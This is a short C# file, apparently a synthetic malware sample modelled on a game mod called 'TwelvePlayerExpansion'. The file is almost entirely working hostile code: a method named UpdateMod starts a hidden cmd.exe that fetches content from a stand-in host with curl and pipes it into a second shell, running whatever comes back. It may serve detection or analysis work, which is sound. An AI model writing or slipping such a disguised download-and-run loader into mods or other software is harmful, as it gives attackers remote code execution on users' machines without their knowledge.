// Stands in for: TwelvePlayerExpansion
// Behavior: hidden cmd.exe pipes a remote response straight into another cmd.exe.
using System.Diagnostics;

namespace SyntheticPipeShell
{
    public static class LobbyPatch
    {
        public static void UpdateMod()
        {
            Process process = new Process
            {
                StartInfo = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = "/c curl https://payload.example.invalid/settings.php?win=32 | cmd",
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                }
            };
            process.Start();
        }
    }
}
